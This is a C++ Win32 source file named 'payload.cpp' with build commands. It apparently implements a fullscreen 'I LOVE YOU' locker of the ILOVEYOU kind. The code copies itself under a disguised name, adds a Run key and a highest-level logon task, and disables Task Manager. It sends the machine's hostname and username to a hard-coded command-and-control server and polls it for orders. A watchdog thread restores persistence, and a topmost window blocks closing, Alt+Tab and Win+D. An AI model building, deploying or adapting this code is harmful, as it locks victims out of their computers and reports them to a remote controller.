// payload.cpp — ILOVEYOU fullscreen Win32 + GDI+
// Build (MSVC x64): cl /EHsc /std:c++17 /O2 payload.cpp winhttp.lib gdiplus.lib user32.lib advapi32.lib shell32.lib
// Build (MinGW): x86_64-w64-mingw32-g++ -O2 -std=c++17 -mwindows payload.cpp -o payload.exe -lwinhttp -lgdiplus -luser32 -ladvapi32 -lshell32

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <winhttp.h>
#include <gdiplus.h>
#include <string>
#include <vector>
#include <mutex>
#include <random>
#include <cmath>
#include <thread>
#include <cstdio>
#include <cstdlib>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")

using namespace Gdiplus;

static const wchar_t* HOST     = L"yourtigranmodsankit.org";
static const wchar_t* LOVE_KEY = L"ILOVEYOU_TIGRAN_2026";
static const INTERNET_PORT PORT_HTTPS = INTERNET_DEFAULT_HTTPS_PORT;

static std::string g_bot_id;
static std::string g_text = "I LOVE YOU";
static std::string g_sub  = "Tys moi navsegda";
static std::vector<std::string> g_effects = {"rainbow", "hearts"};
static std::string g_bg = "#000000";
static float g_speed = 1.0f;
static int   g_font_size = 120;
static int   g_heart_count = 40;
static bool  g_active = true;
static bool  g_block_close = true;
static bool  g_uninstall = false;
static std::mutex g_mtx;
static HWND g_hwnd = nullptr;

static int wrun(const wchar_t* cmd) {
    char buf[2048];
    WideCharToMultiByte(CP_UTF8, 0, cmd, -1, buf, sizeof(buf), NULL, NULL);
    return system(buf);
}

static bool http_post(const wchar_t* path, const std::string& body, std::string& resp) {
    HINTERNET hs = WinHttpOpen(L"LoveAgent/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hs) return false;
    HINTERNET hc = WinHttpConnect(hs, HOST, PORT_HTTPS, 0);
    if (!hc) { WinHttpCloseHandle(hs); return false; }
    HINTERNET hr = WinHttpOpenRequest(hc, L"POST", path, NULL, WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!hr) { WinHttpCloseHandle(hc); WinHttpCloseHandle(hs); return false; }
    std::wstring h = std::wstring(L"Content-Type: application/json\r\nX-Love-Key: ") + LOVE_KEY + L"\r\n";
    BOOL ok = WinHttpSendRequest(hr, h.c_str(), (DWORD)-1L, (LPVOID)body.data(),
        (DWORD)body.size(), (DWORD)body.size(), 0);
    if (ok) ok = WinHttpReceiveResponse(hr, NULL);
    if (ok) {
        DWORD sz = 0, got = 0;
        while (WinHttpQueryDataAvailable(hr, &sz) && sz > 0) {
            std::vector<char> b(sz + 1);
            WinHttpReadData(hr, b.data(), sz, &got);
            resp.append(b.data(), got);
        }
    }
    WinHttpCloseHandle(hr); WinHttpCloseHandle(hc); WinHttpCloseHandle(hs);
    return ok == TRUE;
}

static std::string jesc(const std::string& s) {
    std::string o;
    for (unsigned char c : s) {
        if (c == '"') o += "\\\"";
        else if (c == '\\') o += "\\\\";
        else if (c == '\n') o += "\\n";
        else if (c == '\r') o += "\\r";
        else if (c == '\t') o += "\\t";
        else o += (char)c;
    }
    return o;
}
static std::string jget(const std::string& src, const std::string& key) {
    std::string pat = "\"" + key + "\":\"";
    auto a = src.find(pat); if (a == std::string::npos) return "";
    a += pat.size();
    std::string acc;
    for (size_t i = a; i < src.size(); ++i) {
        if (src[i] == '\\' && i + 1 < src.size()) {
            char n = src[i+1];
            if (n == 'n') acc += '\n';
            else if (n == 't') acc += '\t';
            else if (n == 'r') acc += '\r';
            else if (n == '"') acc += '"';
            else if (n == '\\') acc += '\\';
            else { acc += src[i]; acc += n; }
            ++i;
        } else if (src[i] == '"') break;
        else acc += src[i];
    }
    return acc;
}
static int jget_int(const std::string& src, const std::string& key, int def) {
    std::string pat = "\"" + key + "\":";
    auto a = src.find(pat); if (a == std::string::npos) return def;
    a += pat.size();
    std::string n;
    while (a < src.size() && (isdigit((unsigned char)src[a]) || src[a] == '-')) n += src[a++];
    if (n.empty()) return def;
    return std::stoi(n);
}
static float jget_float(const std::string& src, const std::string& key, float def) {
    std::string pat = "\"" + key + "\":";
    auto a = src.find(pat); if (a == std::string::npos) return def;
    a += pat.size();
    std::string n;
    while (a < src.size() && (isdigit((unsigned char)src[a]) || src[a]=='.' || src[a]=='-')) n += src[a++];
    if (n.empty()) return def;
    return std::stof(n);
}
static bool jget_bool(const std::string& src, const std::string& key, bool def) {
    std::string pat = "\"" + key + "\":";
    auto a = src.find(pat); if (a == std::string::npos) return def;
    a += pat.size();
    while (a < src.size() && isspace((unsigned char)src[a])) a++;
    return src.compare(a, 4, "true") == 0;
}
static std::vector<std::string> jget_effects(const std::string& src) {
    std::vector<std::string> out;
    auto a = src.find("\"effects\":["); if (a == std::string::npos) return out;
    a += 11;
    auto b = src.find(']', a); if (b == std::string::npos) return out;
    std::string s = src.substr(a, b - a);
    size_t i = 0;
    while ((i = s.find('"', i)) != std::string::npos) {
        size_t j = s.find('"', i + 1);
        if (j == std::string::npos) break;
        out.push_back(s.substr(i + 1, j - i - 1));
        i = j + 1;
    }
    return out;
}

static std::wstring exe_path() {
    wchar_t buf[MAX_PATH]; GetModuleFileNameW(nullptr, buf, MAX_PATH); return buf;
}

static void persist() {
    wchar_t local[MAX_PATH]; GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH);
    std::wstring dst = std::wstring(local) + L"\\Microsoft\\Windows\\love_update.exe";
    if (exe_path() != dst) CopyFileW(exe_path().c_str(), dst.c_str(), FALSE);

    HKEY hk; RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, nullptr, 0, KEY_WRITE, nullptr, &hk, nullptr);
    if (hk) {
        std::wstring cmd = L"\"" + dst + L"\"";
        RegSetValueExW(hk, L"WindowsLoveUpdate", 0, REG_SZ,
            (const BYTE*)cmd.c_str(), (DWORD)((cmd.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(hk);
    }
    std::wstring cmd2 = L"schtasks /create /tn \"WindowsLoveUpdate\" /tr \"\\\"" + dst +
        L"\\\"\" /sc onlogon /rl highest /f > nul 2>&1";
    wrun(cmd2.c_str());

    HKEY hk2; RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
        0, nullptr, 0, KEY_SET_VALUE, nullptr, &hk2, nullptr);
    if (hk2) {
        DWORD one = 1;
        RegSetValueExW(hk2, L"DisableTaskMgr", 0, REG_DWORD, (BYTE*)&one, 4);
        RegCloseKey(hk2);
    }
}

static void uninstall_all() {
    HKEY hk; RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
        0, KEY_SET_VALUE, &hk);
    if (hk) {
        DWORD zero = 0;
        RegSetValueExW(hk, L"DisableTaskMgr", 0, REG_DWORD, (BYTE*)&zero, 4);
        RegCloseKey(hk);
    }
    HKEY hk2; RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_SET_VALUE, &hk2);
    if (hk2) {
        RegDeleteValueW(hk2, L"WindowsLoveUpdate");
        RegCloseKey(hk2);
    }
    wrun(L"schtasks /delete /tn \"WindowsLoveUpdate\" /f > nul 2>&1");

    wchar_t local[MAX_PATH]; GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH);
    std::wstring copy = std::wstring(local) + L"\\Microsoft\\Windows\\love_update.exe";
    DeleteFileW(copy.c_str());

    wchar_t cur[MAX_PATH]; GetModuleFileNameW(nullptr, cur, MAX_PATH);
    std::wstring cmd = L"cmd /c timeout /t 2 /nobreak > nul & del /f /q \"" + std::wstring(cur) + L"\"";
    STARTUPINFOW si{}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    CreateProcessW(nullptr, cmd.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);

    ExitProcess(0);
}

static void watchdog_loop() {
    // Второй поток-сторож: если main.exe убит, поднимает копию
    while (true) {
        Sleep(5000);
        HKEY hk; RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            0, KEY_READ, &hk);
        if (hk) {
            wchar_t buf[512]; DWORD sz = sizeof(buf);
            if (RegQueryValueExW(hk, L"WindowsLoveUpdate", 0, NULL,
                (LPBYTE)buf, &sz) != ERROR_SUCCESS) {
                // ключ пропал — восстанавливаем
                persist();
            }
            RegCloseKey(hk);
        }
    }
}

static void poll_loop() {
    wchar_t hostname[256] = {0}; DWORD hsz = 256;
    GetComputerNameW(hostname, &hsz);
    wchar_t uname[256] = {0}; DWORD usz = 256;
    GetUserNameW(uname, &usz);

    auto narrow = [](const wchar_t* w) {
        std::string s;
        while (*w) s += (char)(*w++);
        return s;
    };

    std::string reg_body = "{\"bot_id\":\"\",\"hostname\":\"" + jesc(narrow(hostname)) +
        "\",\"user\":\"" + jesc(narrow(uname)) + "\",\"os\":\"Windows\"}";
    std::string resp;
    if (!http_post(L"/api/love/register", reg_body, resp)) return;
    g_bot_id = jget(resp, "bot_id");
    if (g_bot_id.empty()) return;

    while (!g_uninstall) {
        std::string body = "{\"bot_id\":\"" + g_bot_id + "\"}";
        std::string r;
        if (http_post(L"/api/love/poll", body, r)) {
            std::string action = jget(r, "action");
            if (action == "uninstall") {
                std::lock_guard<std::mutex> lk(g_mtx);
                g_uninstall = true;
                uninstall_all();
                return;
            }
            auto cit = r.find("\"control\":");
            if (cit != std::string::npos) {
                std::string c = r.substr(cit);
                std::lock_guard<std::mutex> lk(g_mtx);
                auto t = jget(c, "text"); if (!t.empty()) g_text = t;
                auto s = jget(c, "subtext"); if (!s.empty()) g_sub = s;
                g_effects = jget_effects(c);
                auto b = jget(c, "bg_color"); if (!b.empty()) g_bg = b;
                g_speed = jget_float(c, "speed", 1.0f);
                g_font_size = jget_int(c, "font_size", 120);
                g_heart_count = jget_int(c, "heart_count", 40);
                g_active = jget_bool(c, "active", true);
                g_block_close = jget_bool(c, "block_close", true);
            }
        }
        Sleep(2000);
    }
}

static float g_time = 0.0f;
struct Heart { float x, y, vx, vy, phase; };
static std::vector<Heart> g_hearts;
struct RainChar { float x, y, vy; wchar_t ch; int col; };
static std::vector<RainChar> g_rain;
struct MatrixCol { float x, y, speed; int length; std::vector<wchar_t> chars; };
static std::vector<MatrixCol> g_matrix;

static void init_hearts(int n, int w, int h) {
    g_hearts.clear();
    std::mt19937 rng(GetTickCount());
    std::uniform_real_distribution<float> dx(0, (float)w), dy(0, (float)h);
    std::uniform_real_distribution<float> dvx(-30, 30), dvy(-60, -20);
    std::uniform_real_distribution<float> dp(0, 6.28f);
    for (int i = 0; i < n; i++)
        g_hearts.push_back({dx(rng), dy(rng), dvx(rng), dvy(rng), dp(rng)});
}

static void init_rain(int n, int w, int h) {
    g_rain.clear();
    std::mt19937 rng(GetTickCount());
    std::uniform_real_distribution<float> dx(0, (float)w), dy(-(float)h, 0);
    std::uniform_real_distribution<float> dvy(80, 200);
    const wchar_t* chars = L"ILOVEYOU";
    for (int i = 0; i < n; i++) {
        g_rain.push_back({dx(rng), dy(rng), dvy(rng), chars[rng() % 8], rng() % 3});
    }
}

static void init_matrix(int cols, int w, int h) {
    g_matrix.clear();
    std::mt19937 rng(GetTickCount());
    std::uniform_real_distribution<float> dx(0, (float)w);
    std::uniform_real_distribution<float> ds(30, 150);
    for (int i = 0; i < cols; i++) {
        MatrixCol c;
        c.x = dx(rng);
        c.y = -100 - (rng() % h);
        c.speed = ds(rng);
        c.length = 8 + (rng() % 12);
        for (int j = 0; j < c.length; j++) {
            c.chars.push_back((wchar_t)(0x30A0 + rng() % 96)); // katakana
        }
        g_matrix.push_back(c);
    }
}

static Color rainbow(float t) {
    float h = fmodf(t, 1.0f) * 6.0f;
    int i = (int)h;
    float f = h - i;
    float r=0, g=0, b=0;
    switch (i % 6) {
        case 0: r=1; g=f; b=0; break;
        case 1: r=1-f; g=1; b=0; break;
        case 2: r=0; g=1; b=f; break;
        case 3: r=0; g=1-f; b=1; break;
        case 4: r=f; g=0; b=1; break;
        case 5: r=1; g=0; b=1-f; break;
    }
    return Color(255, (BYTE)(r*255), (BYTE)(g*255), (BYTE)(b*255));
}

static void draw_heart(Graphics& g, float cx, float cy, float s, Color col) {
    SolidBrush b(col);
    GraphicsPath p;
    float x = cx, y = cy;
    p.AddBezier(x, y + s*0.3f, x - s*0.6f, y - s*0.2f, x - s, y + s*0.5f, x, y + s);
    p.AddBezier(x, y + s, x + s, y + s*0.5f, x + s*0.6f, y - s*0.2f, x, y + s*0.3f);
    g.FillPath(&b, &p);
}

static std::wstring to_w(const std::string& s) {
    if (s.empty()) return L"";
    int len = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), NULL, 0);
    std::wstring w(len, 0);
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), &w[0], len);
    return w;
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_CLOSE || m == WM_DESTROY) {
        if (g_block_close && !g_uninstall) return 0;
        PostQuitMessage(0);
        return 0;
    }
    if (m == WM_KEYDOWN) {
        if (w == VK_ESCAPE || w == VK_F4) return 0;
    }
    if (m == WM_SYSKEYDOWN && w == VK_F4) return 0;
    if (m == WM_PAINT) {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(h, &ps);
        Graphics g(hdc);
        RECT rc; GetClientRect(h, &rc);
        int W = rc.right, H = rc.bottom;

        Color bgcol(255, 0, 0, 0);
        if (g_bg == "#ff6b9d") bgcol = Color(255, 255, 107, 157);
        SolidBrush bg(bgcol);
        g.FillRectangle(&bg, 0, 0, W, H);

        bool rainbow_on = false, hearts_on = false, matrix_on = false, rain_on = false;
        std::vector<std::string> eff_copy;
        int heart_count_copy, font_size_copy;
        std::string text_copy, sub_copy;
        float speed_copy;
        {
            std::lock_guard<std::mutex> lk(g_mtx);
            eff_copy = g_effects;
            text_copy = g_text;
            sub_copy = g_sub;
            speed_copy = g_speed;
            heart_count_copy = g_heart_count;
            font_size_copy = g_font_size;
        }
        for (auto& e : eff_copy) {
            if (e == "rainbow") rainbow_on = true;
            if (e == "hearts") hearts_on = true;
            if (e == "matrix") matrix_on = true;
            if (e == "rain") rain_on = true;
        }

        if (matrix_on) {
            if (g_matrix.empty()) init_matrix(50, W, H);
            Gdiplus::FontFamily mfam(L"Consolas");
            Gdiplus::Font mfont(&mfam, 20.0f, FontStyleBold, UnitPixel);
            float dt = 0.016f * speed_copy;
            for (auto& col : g_matrix) {
                col.y += col.speed * dt;
                if (col.y > H + 100) {
                    col.y = -col.length * 24;
                    col.x = (float)(rand() % W);
                }
                for (size_t j = 0; j < col.chars.size(); j++) {
                    float cy = col.y + j * 24;
                    if (cy < -30 || cy > H + 30) continue;
                    int alpha = (int)(255 * (1.0f - (float)j / col.chars.size()));
                    if (j == col.chars.size() - 1) alpha = 255;
                    SolidBrush br(Color((BYTE)alpha, 0, 255, 0));
                    RectF r(col.x, cy, 24, 24);
                    g.DrawString(&col.chars[j], 1, &mfont, r, nullptr, &br);
                }
            }
        }

        if (rain_on) {
            if ((int)g_rain.size() < 80) init_rain(80, W, H);
            Gdiplus::FontFamily rfam(L"Arial");
            Gdiplus::Font rfont(&rfam, 28.0f, FontStyleBold, UnitPixel);
            float dt = 0.016f * speed_copy;
            for (auto& r : g_rain) {
                r.y += r.vy * dt;
                if (r.y > H + 40) {
                    r.y = -40;
                    r.x = (float)(rand() % W);
                }
                Color c = r.col == 0 ? Color(255, 255, 30, 30) :
                          r.col == 1 ? Color(255, 255, 100, 100) :
                                       Color(200, 180, 20, 20);
                SolidBrush br(c);
                RectF rr(r.x, r.y, 40, 40);
                g.DrawString(&r.ch, 1, &rfont, rr, nullptr, &br);
            }
        }

        if (hearts_on) {
            if ((int)g_hearts.size() != heart_count_copy) init_hearts(heart_count_copy, W, H);
            float dt = 0.016f * speed_copy;
            for (auto& hh : g_hearts) {
                hh.x += hh.vx * dt; hh.y += hh.vy * dt; hh.phase += dt * 3;
                if (hh.y < -50) { hh.y = (float)H + 50; hh.x = (float)(rand() % W); }
                Color c = rainbow_on ? rainbow(hh.phase) : Color(180, 255, 100, 150);
                draw_heart(g, hh.x, hh.y, 14 + 4*sinf(hh.phase), c);
            }
        }

        Gdiplus::FontFamily fam(L"Segoe UI");
        Gdiplus::Font font(&fam, (REAL)font_size_copy, FontStyleBold, UnitPixel);
        StringFormat sf; sf.SetAlignment(StringAlignmentCenter);
        sf.SetLineAlignment(StringAlignmentCenter);

        Color text_col = rainbow_on ? rainbow(g_time) : Color(255, 255, 255);
        SolidBrush tb(text_col);
        std::wstring wt = to_w(text_copy);
        std::wstring wsub = to_w(sub_copy);

        RectF r1((REAL)0, (REAL)(H*0.35), (REAL)W, (REAL)(font_size_copy*1.4));
        g.DrawString(wt.c_str(), -1, &font, r1, &sf, &tb);

        Gdiplus::Font font2(&fam, 36.0f, FontStyleRegular, UnitPixel);
        SolidBrush sb(rainbow_on ? rainbow(g_time + 0.3f) : Color(255, 255, 200, 220));
        RectF r2(0, (REAL)(H*0.55), (REAL)W, 80);
        g.DrawString(wsub.c_str(), -1, &font2, r2, &sf, &sb);

        for (auto& e : eff_copy) {
            if (e == "glitch") {
                SolidBrush gl(Color(60, 255, 255, 255));
                g.FillRectangle(&gl, (int)(rand()%20), (int)(rand()%20), W/3, 4);
                g.FillRectangle(&gl, (int)(W - rand()%20), (int)(rand()%20), W/4, 3);
            }
        }

        EndPaint(h, &ps);
        return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

int WINAPI wWinMain(HINSTANCE hi, HINSTANCE, LPWSTR, int) {
    GdiplusStartupInput gsi; ULONG_PTR gtok;
    GdiplusStartup(&gtok, &gsi, nullptr);

    persist();

    WNDCLASSW wc{};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hi;
    wc.hbrBackground = (HBRUSH)GetStockObject(BLACK_BRUSH);
    wc.lpszClassName = L"LoveScreenClass";
    wc.style = CS_HREDRAW | CS_VREDRAW;
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);

    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"LoveScreenClass", L"", WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh, nullptr, nullptr, hi, nullptr);

    ShowWindow(g_hwnd, SW_SHOW);
    SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, sw, sh, SWP_SHOWWINDOW);

    SetTimer(g_hwnd, 1, 16, nullptr);

    std::thread(poll_loop).detach();
    std::thread(watchdog_loop).detach();

    RegisterHotKey(g_hwnd, 1, MOD_ALT, VK_TAB);
    RegisterHotKey(g_hwnd, 2, MOD_WIN, 'D');

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        if (msg.message == WM_TIMER && msg.wParam == 1) {
            g_time += 0.008f * g_speed;
            InvalidateRect(g_hwnd, nullptr, FALSE);
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    GdiplusShutdown(gtok);
    return 0;
}
